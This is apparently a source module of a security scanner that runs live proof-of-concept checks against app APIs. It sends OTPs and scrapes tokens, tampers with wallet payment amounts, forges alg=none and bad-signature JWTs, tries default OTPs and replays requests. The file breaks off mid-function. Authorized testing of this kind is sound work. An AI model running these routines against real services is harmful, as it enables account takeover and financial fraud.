"""KavachScan Pro Max - v5.2.0 direct API/OTP auth + practical live PoC runner.

Additive module. Every active probe is:
  * explicitly authorized (authorized_test_account=True enforced by the API layer),
  * restricted to public HTTP(S) origins (SSRF guard),
  * static-HTML-200 filtered so marketing pages never look like APIs,
  * bounded in probe count and concurrency,
  * token-masked in every stored/report artifact.
"""

from __future__ import annotations

import asyncio
import copy
import json
import re
import time
from datetime import datetime
from urllib.parse import urlparse

import httpx

from scanner.api_tamper_verifier import (
    MAX_PROBE_BODY,
    _body_json,
    _confirms_tampered_amount,
    _craft_alg_none,
    _craft_bad_signature,
    _detect_amount_key,
    _extract_balance,
    _headers,
    _is_noise_host,
    _is_static_html_without_mutation,
    _read_balance,
    _redact_text,
    _regex_balance,
    _replace_money_fields,
    build_auto_fill_tamper_config,
    mask_token,
)
from scanner.web_auditor import is_public_target, normalize_url

# ---------------------------------------------------------------------------
# Candidate routes / fields
# ---------------------------------------------------------------------------
SMS_OTP_PATHS = (
    "/api/send-otp",
    "/api/otp/send",
    "/api/v1/auth/send-otp",
    "/api/user/sendCode",
    "/api/sms/send",
    "/v1/login/otp",
)
LOGIN_PATHS = (
    "/api/login",
    "/api/verify-otp",
    "/api/v1/login",
    "/api/user/login",
    "/api/auth/login",
    "/api/user/loginByCode",
    "/v1/auth/token",
)
PROFILE_PATHS = (
    "/api/user/info",
    "/api/wallet/balance",
    "/v2/purchase",
    "/api/wallet",
    "/api/balance",
    "/api/v1/wallet/balance",
    "/api/user/profile",
    "/api/profile",
    "/profile",
)
OTP_FIELDS = (
    "otp",
    "otp_code",
    "code",
    "verify_code",
    "verification_code",
    "sms_code",
    "smscode",
)
TOKEN_KEYS = (
    "access_token",
    "accessToken",
    "auth_token",
    "id_token",
    "session_id",
    "sessionId",
    "session_token",
    "jwt",
    "token",
)
SENSITIVE_KEYS = (
    "balance",
    "wallet",
    "coins",
    "credits",
    "token",
    "user",
    "user_id",
    "uid",
    "phone",
    "mobile",
    "email",
    "name",
    "profile",
    "account",
)
WEAK_OTPS = ("0000", "1234", "123456")
RATE_LIMIT_MARKERS = (
    "too many",
    "rate limit",
    "ratelimit",
    "try again later",
    "temporarily blocked",
    "account locked",
    "locked",
    "slow down",
    "wait ",
)
REPLAY_GUARD_MARKERS = (
    "duplicate",
    "already",
    "replay",
    "idempotent",
    "processed",
    "重复",
    "already processed",
)

PRACTICAL_CHECK_TYPES = (
    "wallet_amount_tamper",
    "otp_response_leak",
    "otp_weak_backdoor",
    "otp_rate_limit",
    "jwt_alg_none_tamper",
    "unauth_replay",
)


# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------
def _origin(url: str) -> str:
    parsed = urlparse(normalize_url(url) if url else "")
    if not parsed.scheme or not parsed.netloc:
        return ""
    return f"{parsed.scheme}://{parsed.netloc}"


def _assert_public(url: str, label: str = "target_url") -> str:
    normalized = normalize_url((url or "").strip())
    if not normalized:
        raise ValueError(f"{label} is required")
    parsed = urlparse(normalized)
    host = (parsed.hostname or "").lower().rstrip(".")
    if not host:
        raise ValueError(f"{label} has an invalid hostname")
    if _is_noise_host(host):
        raise ValueError(f"{label} is an SDK/CDN noise host and is filtered")
    allowed, _resolved, reason = is_public_target(normalized)
    if not allowed:
        raise ValueError(f"{label} blocked: {reason}")
    return normalized


def _endpoint_urls(target: str, paths: tuple[str, ...], explicit: str = "") -> list[str]:
    urls: list[str] = []
    if explicit.strip():
        urls.append(normalize_url(explicit.strip()))
    origin = _origin(target)
    parsed = urlparse(normalize_url(target))
    if parsed.path and parsed.path not in ("", "/"):
        urls.append(f"{origin}{parsed.path}")
    for path in paths:
        urls.append(f"{origin}{path}")
    out: list[str] = []
    seen: set[str] = set()
    for url in urls:
        key = url.rstrip("/")
        if key and key not in seen:
            seen.add(key)
            out.append(url)
    return out


def _mask_phone(phone: str) -> str:
    digits = re.sub(r"\D", "", phone or "")
    if len(digits) < 6:
        return "***"
    return f"{digits[:2]}****{digits[-2:]}"


def _digits(phone: str) -> str:
    return re.sub(r"\D", "", phone or "")


def _json_like_attempt(attempt: dict) -> bool:
    return bool(attempt.get("json") is not None and not attempt.get("static_html"))


def _ok_attempt(attempt: dict) -> bool:
    status = int(attempt.get("status") or 0)
    return _json_like_attempt(attempt) and 200 <= status < 300


def _success_markers(obj) -> bool:
    if not isinstance(obj, dict):
        return False
    for key in ("success", "ok", "verified", "authenticated"):
        if obj.get(key) is True:
            return True
    for key in ("code", "status", "errno", "retcode"):
        value = obj.get(key)
        if isinstance(value, (int, str)) and str(value).lower() in (
            "0", "1", "200", "true", "ok", "success",
        ):
            return True
    message = str(obj.get("msg") or obj.get("message") or obj.get("error") or "").lower()
    return any(word in message for word in ("success", "logged in", "login ok", "verified", "credited"))


def _has_sensitive_payload(obj, depth: int = 0) -> bool:
    if depth > 5 or obj is None:
        return False
    if isinstance(obj, dict):
        for key, value in obj.items():
            low = str(key).lower()
            if any(marker == low or marker in low for marker in SENSITIVE_KEYS):
                if not isinstance(value, (dict, list)) or value:
                    return True
            if _has_sensitive_payload(value, depth + 1):
                return True
        return False
    if isinstance(obj, list):
        return any(_has_sensitive_payload(item, depth + 1) for item in obj[:20])
    return False


def _find_otp(obj, depth: int = 0):
    if depth > 5 or obj is None:
        return None
    if isinstance(obj, dict):
        lowered = {str(k).lower(): (k, v) for k, v in obj.items()}
        for field in OTP_FIELDS:
            if field not in lowered:
                continue
            _real_key, value = lowered[field]
            if _otp_value_ok(value):
                return field, str(value).strip()
        for value in obj.values():
            found = _find_otp(value, depth + 1)
            if found:
                return found
    elif isinstance(obj, list):
        for item in obj[:30]:
            found = _find_otp(item, depth + 1)
            if found:
                return found
    return None


def _otp_value_ok(value) -> bool:
    if isinstance(value, bool) or value is None:
        return False
    if isinstance(value, (int, float)):
        text = str(int(value)) if float(value).is_integer() else str(value)
    else:
        text = str(value).strip()
    if len(text) < 4 or len(text) > 10:
        return False
    if text.lower() in ("true", "false", "null", "none", "ok", "success"):
        return False
    if text.isdigit():
        return text not in ("0", "1", "200", "201", "400", "401", "403", "404", "422", "500")
    return bool(re.fullmatch(r"[A-Za-z0-9]{4,10}", text)) and any(ch.isdigit() for ch in text)


def _find_otp_in_text(text: str):
    match = re.search(
        r'(?i)["\']?(otp|otp_code|sms_code|verify_code|verification_code)["\']?\s*[:=]\s*["\']?([A-Za-z0-9]{4,10})',
        text or "",
    )
    if match and _otp_value_ok(match.group(2)):
        return match.group(1).lower(), match.group(2)
    return None


def _extract_token(obj, depth: int = 0):
    if depth > 6 or obj is None:
        return ""
    if isinstance(obj, dict):
        lowered = {str(k): v for k, v in obj.items()}
        for key in TOKEN_KEYS:
            value = lowered.get(key)
            if isinstance(value, str) and len(value.strip()) >= 8:
                return value.strip()
        for lowered_key, value in lowered.items():
            if lowered_key.lower() in {k.lower() for k in TOKEN_KEYS}:
                if isinstance(value, str) and len(value.strip()) >= 8:
                    return value.strip()
        for value in obj.values():
            found = _extract_token(value, depth + 1)
            if found:
                return found
    elif isinstance(obj, list):
        for item in obj[:20]:
            found = _extract_token(item, depth + 1)
            if found:
                return found
    elif isinstance(obj, str) and obj.count(".") == 2 and len(obj) > 30:
        return obj
    return ""


def _token_from_response(resp: httpx.Response, body) -> tuple[str, str]:
    token = _extract_token(body)
    if token:
        return token, "json"
    for header in ("authorization", "x-auth-token", "x-access-token", "token"):
        value = (resp.headers.get(header) or "").strip()
        if value:
            return re.sub(r"(?i)^bearer\s+", "", value), f"header:{header}"
    cookies = []
    try:
        cookies = resp.headers.get_list("set-cookie")
    except Exception:
        raw_cookie = resp.headers.get("set-cookie") or ""
        cookies = [raw_cookie] if raw_cookie else []
    pairs = []
    for cookie in cookies:
        pair = cookie.split(";", 1)[0].strip()
        if pair and "=" in pair:
            name, value = pair.split("=", 1)
            if len(value) >= 8:
                pairs.append(f"{name.strip()}={value.strip()}")
    if pairs:
        return "; ".join(pairs), "set-cookie"
    return "", "none"


def _clean_token(raw: str) -> str:
    text = (raw or "").strip()
    return re.sub(r"(?i)^bearer\s+", "", text).strip()


def _mask_header_value(name: str, value: str) -> str:
    low = name.lower()
    if low in ("authorization", "token", "x-auth-token", "x-access-token"):
        return mask_token(value)
    if low == "cookie":
        return re.sub(
            r"=([^;]{8,})",
            lambda match: "=" + mask_token(match.group(1)),
            value,
        )
    return value


def _curl_request(method: str, url: str, headers: dict, body) -> str:
    parts = [f"curl -sS -X {(method or 'POST').upper()} '{url}'"]
    for key, value in (headers or {}).items():
        if str(key).lower() in ("content-length", "host"):
            continue
        parts.append(f"-H '{key}: {_mask_header_value(str(key), str(value))}'")
    if body is not None:
        try:
            serialized = json.dumps(body, ensure_ascii=False)
        except Exception:
            serialized = "{}"
        parts.append(f"--data '{serialized}'")
    return " \\\n  ".join(parts)


async def _post_attempt(
    client: httpx.AsyncClient,
    url: str,
    body: dict,
    headers: dict,
    sem: asyncio.Semaphore,
) -> dict:
    async with sem:
        started = time.perf_counter()
        try:
            resp = await client.post(url, json=body, headers=headers)
        except Exception as exc:
            return {
                "url": url,
                "method": "POST",
                "request_body": body,
                "status": 0,
                "error": type(exc).__name__,
                "json": None,
                "text": "",
                "static_html": False,
                "duration_ms": int((time.perf_counter() - started) * 1000),
            }
        static_html = _is_static_html_without_mutation(resp)
        data = None if static_html else _body_json(resp)
        return {
            "url": url,
            "method": "POST",
            "request_body": body,
            "status": int(resp.status_code or 0),
            "content_type": (resp.headers.get("content-type") or "")[:80],
            "json": data,
            "text": _redact_text(resp.text, MAX_PROBE_BODY),
            "headers": {str(k): str(v) for k, v in resp.headers.items()},
            "static_html": static_html,
            "duration_ms": int((time.perf_counter() - started) * 1000),
        }


def _response_from_attempt(attempt: dict) -> httpx.Response:
    """Rebuild a lightweight response so token extraction can read headers."""
    return httpx.Response(
        int(attempt.get("status") or 0),
        headers=attempt.get("headers") or {},
        text=attempt.get("text") or "",
    )


def _attempt_summary(attempt: dict) -> dict:
    return {
        "url": attempt.get("url"),
        "status": attempt.get("status"),
        "json_like": _json_like_attempt(attempt),
        "static_html": attempt.get("static_html"),
        "error": attempt.get("error"),
    }


def _otp_leak_payload(attempt: dict):
    if not attempt or not _json_like_attempt(attempt):
        return None
    found = _find_otp(attempt.get("json"))
    if found:
        return found
    return _find_otp_in_text(attempt.get("text") or "")


def _base_headers(auth_token: str = "", authorized: bool = True) -> dict:
    headers = _headers(auth_token, authorized=authorized)
    headers["X-Kavach-Practical-Lab"] = "authorized-live-poc"
    return headers


def _explain(check: str, vulnerable: bool, hi: bool) -> str:
    protected_en = {
        "wallet_amount_tamper": "Server rejected or did not credit the tampered amount; before/after balance did not increase.",
        "otp_response_leak": "OTP was not exposed in the JSON response body.",
        "otp_weak_backdoor": "Default/backdoor OTPs were rejected by the live login endpoint.",
        "otp_rate_limit": "Rapid invalid OTP attempts triggered throttling or lockout.",
        "jwt_alg_none_tamper": "Forged alg=none and bad-signature tokens were rejected.",
        "unauth_replay": "Unauthenticated and duplicate replay requests were rejected or guarded.",
    }
    vulnerable_en = {
        "wallet_amount_tamper": "A client-supplied tampered amount was accepted and the test wallet balance increased.",
        "otp_response_leak": "The OTP was returned inside the API response, so anyone with the response can complete login.",
        "otp_weak_backdoor": "A default/backdoor OTP completed login on the authorized test account.",
        "otp_rate_limit": "No rate limit or lockout was observed after repeated invalid OTP attempts.",
        "jwt_alg_none_tamper": "A forged unsigned or bad-signature token was accepted by the protected endpoint.",
        "unauth_replay": "The endpoint accepted an unauthenticated request and/or credited a duplicate replay.",
    }
    protected_hi = {
        "wallet_amount_tamper": "Server ne tampered amount reject kiya ya credit nahi kiya; before/after balance nahi badha.",
        "otp_response_leak": "OTP JSON response body me expose nahi hua.",
        "otp_weak_backdoor": "Default/backdoor OTP live login endpoint par reject hue.",
        "otp_rate_limit": "Rapid invalid OTP attempts par throttling ya lockout trigger hua.",
        "jwt_alg_none_tamper": "Forged alg=none aur bad-signature tokens reject hue.",
        "unauth_replay": "Unauthenticated aur duplicate replay requests reject ya guarded the.",
    }
    vulnerable_hi = {
        "wallet_amount_tamper": "Client se aaya tampered amount accept hua aur test wallet balance badh gaya.",
        "otp_response_leak": "OTP API response me return hua, jisse response dekhne wala login complete kar sakta hai.",
        "otp_weak_backdoor": "Default/backdoor OTP se authorized test account par login ho gaya.",
        "otp_rate_limit": "Repeated invalid OTP ke baad bhi rate limit ya lockout nahi mila.",
        "jwt_alg_none_tamper": "Forged unsigned ya bad-signature token protected endpoint par accept hua.",
        "unauth_replay": "Endpoint ne unauthenticated request accept ki aur/ya duplicate replay credit kiya.",
    }
    source = vulnerable_hi if hi else vulnerable_en
    fallback = protected_hi if hi else protected_en
    return source.get(check) if vulnerable else fallback.get(check, "")


def _check_result(
    check_type: str,
    *,
    vulnerable: bool,
    http_status: int = 0,
    endpoint: str = "",
    method: str = "POST",
    before_balance=None,
    after_balance=None,
    diff_balance=None,
    raw_request_curl: str = "",
    raw_response_json: str = "",
    extra: dict | None = None,
) -> dict:
    result = {
        "ok": True,
        "check_type": check_type,
        "vulnerable": bool(vulnerable),
        "protected": not bool(vulnerable),
        "verdict": "VULNERABLE" if vulnerable else "PROTECTED",
        "badge": "VULNERABLE" if vulnerable else "PROTECTED",
        "http_status": int(http_status or 0),
        "endpoint": endpoint,
        "method": (method or "POST").upper(),
        "before_balance": before_balance,
        "after_balance": after_balance,
        "balance_diff": diff_balance,
        "raw_request_curl": raw_request_curl,
        "raw_response_json": raw_response_json,
        "explanation_en": _explain(check_type, vulnerable, False),
        "explanation_hi": _explain(check_type, vulnerable, True),
        "executed_at": datetime.utcnow().isoformat(),
        "safety": {
            "authorized_test_account_required": True,
            "static_html_200_rejected": True,
            "raw_token_stored": False,
        },
    }
    if extra:
        result.update(extra)
    return result


async def _send_otp_core(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    auth_token: str = "",
    sem: asyncio.Semaphore | None = None,
) -> dict:
    sem = sem or asyncio.Semaphore(4)
    digits = _digits(phone)
    bodies = [
        {"phone": digits},
        {"mobile": digits},
        {"account": digits},
    ]
    headers = _base_headers(auth_token, authorized=True)
    urls = _endpoint_urls(target, SMS_OTP_PATHS)

    async def probe_path(url: str) -> list[dict]:
        attempts = []
        for body in bodies:
            attempt = await _post_attempt(client, url, body, headers, sem)
            attempts.append(attempt)
            if _json_like_attempt(attempt):
                break
        return attempts

    groups = await asyncio.gather(*(probe_path(url) for url in urls[:6]))
    attempts = [attempt for group in groups for attempt in group]
    preferred = next((a for a in attempts if _ok_attempt(a)), None)
    preferred = preferred or next((a for a in attempts if _json_like_attempt(a)), None)
    leak = _otp_leak_payload(preferred) if preferred else None
    leak_field = leak[0] if leak else ""
    leak_value = leak[1] if leak else ""
    return {
        "ok": True,
        "target_url": target,
        "phone_masked": _mask_phone(phone),
        "endpoint_used": (preferred or {}).get("url") or "",
        "http_status": (preferred or {}).get("status") or 0,
        "json_response": (preferred or {}).get("json"),
        "raw_response_json": (preferred or {}).get("text") or "",
        "otp_leaked_in_response": bool(leak),
        "leaked_otp_field": leak_field,
        "leaked_otp_value": leak_value,
        "probed_count": len(attempts),
        "probes": [_attempt_summary(item) for item in attempts[:12]],
        "static_html_filtered": sum(1 for item in attempts if item.get("static_html")),
        "raw_request_curl": _curl_request(
            "POST",
            (preferred or {}).get("url") or urls[0],
            headers,
            {"phone": digits},
        ),
        "explanation_en": (
            "OTP is exposed in the JSON response; an attacker can read it and complete login."
            if leak
            else "OTP was not found in the live JSON response body."
        ),
        "explanation_hi": (
            "OTP JSON response me expose hua; attacker use padh kar login complete kar sakta hai."
            if leak
            else "Live JSON response body me OTP nahi mila."
        ),
        "safety": {
            "authorized_test_account_required": True,
            "raw_token_stored": False,
            "static_html_200_rejected": True,
        },
    }


async def direct_api_send_otp(
    target_url: str,
    phone: str,
    auth_token: str = "",
) -> dict:
    target = _assert_public(target_url, "target_url")
    if len(_digits(phone)) < 6:
        raise ValueError("A valid authorized test phone number is required")
    timeout = httpx.Timeout(12.0, connect=6.0)
    async with httpx.AsyncClient(timeout=timeout, follow_redirects=False) as client:
        return await _send_otp_core(client, target, phone, _clean_token(auth_token))


async def _login_probe_core(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    *,
    password: str = "",
    otp: str = "",
    mode: str = "password",
    login_url: str = "",
    sem: asyncio.Semaphore | None = None,
) -> dict:
    sem = sem or asyncio.Semaphore(4)
    digits = _digits(phone)
    headers = _base_headers("", authorized=True)
    urls = _endpoint_urls(target, LOGIN_PATHS, explicit=login_url)

    if mode == "otp":
        if not (otp or "").strip():
            raise ValueError("OTP is required for 2-step OTP login")
        bodies = [
            {"phone": digits, "otp": otp.strip()},
            {"mobile": digits, "otp": otp.strip()},
            {"phone": digits, "code": otp.strip()},
            {"mobile": digits, "verify_code": otp.strip()},
            {"account": digits, "otp": otp.strip()},
        ]
    else:
        if not (password or "").strip():
            raise ValueError("Password is required for password login")
        bodies = [
            {"phone": digits, "password": password},
            {"mobile": digits, "password": password},
            {"account": digits, "password": password},
            {"username": digits, "password": password},
            {"mobile": digits, "passwd": password},
        ]

    async def probe_path(url: str) -> list[dict]:
        attempts = []
        for body in bodies[:4]:
            attempt = await _post_attempt(client, url, body, headers, sem)
            attempts.append(attempt)
            if _json_like_attempt(attempt):
                token, source = _token_from_response(
                    _response_from_attempt(attempt),
                    attempt.get("json"),
                )
                if token or _success_markers(attempt.get("json")):
                    break
        return attempts

    groups = await asyncio.gather(*(probe_path(url) for url in urls[:7]))
    attempts = [attempt for group in groups for attempt in group]
    winner = None
    winner_token = ""
    winner_source = "none"
    for attempt in sorted(attempts, key=lambda a: 0 if _ok_attempt(a) else 1):
        if not _json_like_attempt(attempt):
            continue
        token, source = _token_from_response(
            _response_from_attempt(attempt),
            attempt.get("json"),
        )
        if token:
            winner, winner_token, winner_source = attempt, token, source
            break
        if _ok_attempt(attempt) and _success_markers(attempt.get("json")) and winner is None:
            winner = attempt
    if winner is None:
        winner = next((a for a in attempts if _ok_attempt(a)), None)
        winner = winner or next((a for a in attempts if _json_like_attempt(a)), None)
    return {
        "ok": True,
        "target_url": target,
        "login_mode": mode,
        "phone_masked": _mask_phone(phone),
        "endpoint_used": (winner or {}).get("url") or "",
        "http_status": (winner or {}).get("status") or 0,
        "login_success": bool(winner_token),
        "auth_token": winner_token,
        "auth_token_masked": mask_token(winner_token),
        "token_source": winner_source,
        "json_response": (winner or {}).get("json"),
        "raw_response_json": (winner or {}).get("text") or "",
        "probed_count": len(attempts),
        "probes": [_attempt_summary(item) for item in attempts[:14]],
        "static_html_filtered": sum(1 for item in attempts if item.get("static_html")),
        "raw_request_curl": _curl_request(
            "POST",
            (winner or {}).get("url") or urls[0],
            headers,
            bodies[0],
        ),
        "safety": {
            "authorized_test_account_required": True,
            "raw_token_stored": False,
            "static_html_200_rejected": True,
        },
    }


async def _fetch_balance_any(
    client: httpx.AsyncClient,
    target: str,
    balance_check_url: str,
    token: str,
) -> dict:
    attempts: list[dict] = []
    urls = []
    if balance_check_url.strip():
        urls.append(normalize_url(balance_check_url.strip()))
    urls.extend(_endpoint_urls(target, PROFILE_PATHS))
    seen: set[str] = set()
    for url in urls:
        if not url or url.rstrip("/") in seen:
            continue
        seen.add(url.rstrip("/"))
        try:
            resp = await client.get(url, headers=_base_headers(token, authorized=bool(token)))
        except Exception as exc:
            attempts.append({"url": url, "status": 0, "error": type(exc).__name__})
            continue
        static_html = _is_static_html_without_mutation(resp)
        balance = None
        if not static_html:
            try:
                balance = _extract_balance(resp.json())
            except Exception:
                balance = None
            if balance is None:
                balance = _regex_balance(resp.text or "")
        attempts.append(
            {
                "url": url,
                "status": resp.status_code,
                "balance_found": balance is not None,
                "static_html": static_html,
            }
        )
        if balance is not None:
            return {
                "ok": True,
                "url": url,
                "status": resp.status_code,
                "balance": balance,
                "attempts": attempts,
            }
    return {"ok": False, "url": "", "status": 0, "balance": None, "attempts": attempts}


async def direct_api_login(
    target_url: str,
    phone: str,
    password: str = "",
    otp: str = "",
    mode: str = "password",
    login_url: str = "",
    balance_check_url: str = "",
    auth_token: str = "",
) -> dict:
    target = _assert_public(target_url, "target_url")
    if login_url.strip():
        _assert_public(login_url, "login_url")
    if balance_check_url.strip():
        _assert_public(balance_check_url, "balance_check_url")
    if len(_digits(phone)) < 6:
        raise ValueError("A valid authorized test phone number is required")
    if mode not in ("password", "otp"):
        mode = "otp" if otp else "password"
    timeout = httpx.Timeout(16.0, connect=6.0)
    async with httpx.AsyncClient(timeout=timeout, follow_redirects=False) as client:
        login = await _login_probe_core(
            client,
            target,
            phone,
            password=password,
            otp=otp,
            mode=mode,
            login_url=login_url,
        )
        token = login.get("auth_token") or _clean_token(auth_token)
        balance = await _fetch_balance_any(client, target, balance_check_url, token)
    origin = _origin(target)
    endpoints = [url for url in (login.get("endpoint_used"), balance.get("url")) if url]
    try:
        auto_fill = await build_auto_fill_tamper_config(
            urls=endpoints + [target],
            text="",
            endpoints=endpoints,
            origins=[origin] if origin else [],
            run_precheck=False,
            token=token,
        )
    except Exception:
        auto_fill = {
            "primary_origin": origin,
            "suggested_transaction_url": target,
            "suggested_balance_url": balance.get("url") or "",
            "auto_filled_tamper_ready": bool(target),
            "badge": "⚡ Auto-Fill Ready" if target else "No tamper target found",
        }
    return {
        **login,
        "before_balance": balance.get("balance"),
        "balance_url": balance.get("url") or "",
        "balance_http_status": balance.get("status") or 0,
        "balance_attempts": balance.get("attempts") or [],
        "auto_fill_tamper_config": auto_fill,
        "explanation_en": (
            "Login succeeded and the live session token + wallet balance were captured."
            if login.get("login_success")
            else "No login token was returned by the probed JSON endpoints; verify the login URL or credentials."
        ),
        "explanation_hi": (
            "Login successful hua aur live session token + wallet balance capture ho gaya."
            if login.get("login_success")
            else "Probed JSON endpoints se login token nahi mila; login URL ya credentials verify karein."
        ),
    }


# ---------------------------------------------------------------------------
# Individual practical checks
# ---------------------------------------------------------------------------
def _tamper_payload(sample_payload, original: float, tampered: float) -> tuple[dict, int]:
    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": original}
    changed = _replace_money_fields(payload, float(original), float(tampered))
    if changed == 0:
        key = _detect_amount_key(json.dumps(payload, ensure_ascii=False)) or "amount"
        payload[key] = int(tampered) if float(tampered).is_integer() else tampered
        changed = 1
    return payload, changed


async def _wallet_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    original: float,
    tampered: float,
    sample_payload: dict | None,
    method: str,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    payload, changed = _tamper_payload(sample_payload, original, tampered)
    headers = _base_headers(token, authorized=True)
    before_result, before_attempts = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    status = 0
    body_text = ""
    static_html = False
    confirms = False
    error = ""
    try:
        resp = await client.request(method, target, headers=headers, json=payload)
        status = int(resp.status_code or 0)
        body_text = _redact_text(resp.text)
        static_html = _is_static_html_without_mutation(resp)
        confirms = False if static_html else _confirms_tampered_amount(resp, tampered)
        json_body = None if static_html else _body_json(resp)
    except Exception as exc:
        json_body = None
        error = type(exc).__name__
    after_result, _ = await _read_balance(
        client, target, balance_url or before_result.get("url") or "", token
    )
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    vulnerable = False
    if diff is not None:
        vulnerable = diff >= max(1.0, (tampered - original) * 0.5)
    if not vulnerable and 200 <= status < 300 and not static_html and confirms:
        vulnerable = _success_markers(json_body) or (diff is None or diff > 0)
    if static_html:
        vulnerable = False
    return _check_result(
        "wallet_amount_tamper",
        vulnerable=vulnerable,
        http_status=status,
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(method, target, headers, payload),
        raw_response_json=body_text,
        extra={
            "payload_sent": payload,
            "amount_fields_changed": changed,
            "confirms_tampered_amount": confirms,
            "static_html_endpoint": static_html,
            "main_error": error,
            "balance_url": before_result.get("url") or "",
            "balance_probe_attempts": before_attempts[:8],
        },
    )


async def _jwt_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    method: str,
) -> dict:
    token = _clean_token(token)
    if not token or token.count(".") != 2:
        return _check_result(
            "jwt_alg_none_tamper",
            vulnerable=False,
            endpoint=balance_url or target,
            method="GET",
            extra={
                "applicable": False,
                "skipped": True,
                "reason": "Provided token is not a JWT (no header.payload.signature shape)",
            },
        )
    urls = []
    if balance_url.strip():
        urls.append(normalize_url(balance_url.strip()))
    urls.extend(_endpoint_urls(target, PROFILE_PATHS))
    profile_url = ""
    baseline_status = 0
    baseline_json = None
    for url in urls:
        try:
            resp = await client.get(url, headers=_base_headers(token, authorized=True))
        except Exception:
            continue
        if _is_static_html_without_mutation(resp):
            continue
        try:
            data = resp.json()
        except Exception:
            data = None
        if 200 <= resp.status_code < 300 and data is not None:
            profile_url, baseline_status, baseline_json = url, resp.status_code, data
            break
    if not profile_url:
        profile_url = urls[0] if urls else target
    probes = {}
    for label, forged in (
        ("alg_none", _craft_alg_none(token)),
        ("bad_signature", _craft_bad_signature(token)),
    ):
        if not forged:
            continue
        try:
            resp = await client.get(profile_url, headers=_base_headers(forged, authorized=True))
            static_html = _is_static_html_without_mutation(resp)
            try:
                data = None if static_html else resp.json()
            except Exception:
                data = None
            accepted = (
                200 <= resp.status_code < 300
                and data is not None
                and not static_html
                and _has_sensitive_payload(data)
            )
            probes[label] = {
                "status": resp.status_code,
                "accepted": accepted,
                "body_preview": _redact_text(resp.text, 300),
                "raw_request_curl": _curl_request(
                    "GET", profile_url, _base_headers(forged, authorized=True), None
                ),
            }
        except Exception as exc:
            probes[label] = {"status": 0, "accepted": False, "error": type(exc).__name__}
    alg = probes.get("alg_none") or {}
    bad = probes.get("bad_signature") or {}
    vulnerable = bool(alg.get("accepted") or bad.get("accepted"))
    return _check_result(
        "jwt_alg_none_tamper",
        vulnerable=vulnerable,
        http_status=(alg.get("status") or bad.get("status") or 0),
        endpoint=profile_url,
        method="GET",
        raw_request_curl=(alg.get("raw_request_curl") or bad.get("raw_request_curl") or ""),
        raw_response_json=(alg.get("body_preview") or bad.get("body_preview") or ""),
        extra={
            "applicable": True,
            "baseline_status": baseline_status,
            "baseline_json_like": baseline_json is not None,
            "alg_none": alg,
            "bad_signature": bad,
            "token_masked": mask_token(token),
        },
    )


async def _unauth_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    original: float,
    sample_payload: dict | None,
    method: str,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    payload, _ = _tamper_payload(sample_payload, original, original)
    unauth_headers = {
        "User-Agent": "KavachScan-Authorized-Practical-Lab/5.2.0",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "X-Kavach-Authorized-Test": "true",
    }
    unauth_status = 0
    unauth_accepted = False
    unauth_body = ""
    try:
        resp = await client.request(method, target, headers=unauth_headers, json=payload)
        unauth_status = resp.status_code
        static_html = _is_static_html_without_mutation(resp)
        try:
            data = None if static_html else resp.json()
        except Exception:
            data = None
        unauth_body = _redact_text(resp.text, 300)
        unauth_accepted = (
            200 <= unauth_status < 300
            and data is not None
            and not static_html
            and (_success_markers(data) or _has_sensitive_payload(data))
        )
    except Exception:
        pass

    before_result, _ = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    first_status = 0
    second_status = 0
    first_body = ""
    second_body = ""
    guard_present = False
    both_success = False
    second_ok = False
    if token:
        auth_headers = _base_headers(token, authorized=True)
        try:
            first = await client.request(method, target, headers=auth_headers, json=payload)
            first_status = first.status_code
            first_body = _redact_text(first.text, 240)
        except Exception:
            first_status = 0
        try:
            second = await client.request(
                method,
                target,
                headers={**auth_headers, "X-Kavach-Replay-Probe": "1"},
                json=payload,
            )
            second_status = second.status_code
            second_body = _redact_text(second.text, 240)
            second_data = None
            try:
                second_data = second.json()
            except Exception:
                second_data = None
            second_ok = 200 <= second_status < 300
            message = json.dumps(second_data or {}, ensure_ascii=False).lower() + " " + second_body.lower()
            guard_present = second_status in (409, 422, 429) or any(
                marker in message for marker in REPLAY_GUARD_MARKERS
            )
            both_success = (
                200 <= first_status < 300
                and second_ok
                and (_success_markers(second_data) or _has_sensitive_payload(second_data))
            )
        except Exception:
            second_status = 0

    after_result, _ = await _read_balance(client, target, balance_url or before_result.get("url") or "", token)
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    credited_again = bool(diff is not None and diff >= max(1.0, original * 0.5))
    vulnerable = bool(
        unauth_accepted
        or (both_success and not guard_present and (credited_again if diff is not None else True))
    )
    curl_headers = unauth_headers
    return _check_result(
        "unauth_replay",
        vulnerable=vulnerable,
        http_status=unauth_status,
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(method, target, curl_headers, payload),
        raw_response_json=unauth_body,
        extra={
            "unauth_status": unauth_status,
            "unauth_accepted": unauth_accepted,
            "replay_first_status": first_status,
            "replay_second_status": second_status,
            "idempotency_guard_present": guard_present,
            "replay_both_success": both_success,
            "credited_again": credited_again,
            "replay_first_body": first_body,
            "replay_second_body": second_body,
        },
    )


async def _otp_weak_check(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    login_url: str,
    sem: asyncio.Semaphore | None = None,
) -> dict:
    digits = _digits(phone)
    headers = _base_headers("", authorized=True)
    urls = _endpoint_urls(target, LOGIN_PATHS, explicit=login_url)
    body_patterns = (
        {"phone": digits, "otp": "{otp}"},
        {"mobile": digits, "code": "{otp}"},
        {"account": digits, "otp": "{otp}"},
    )
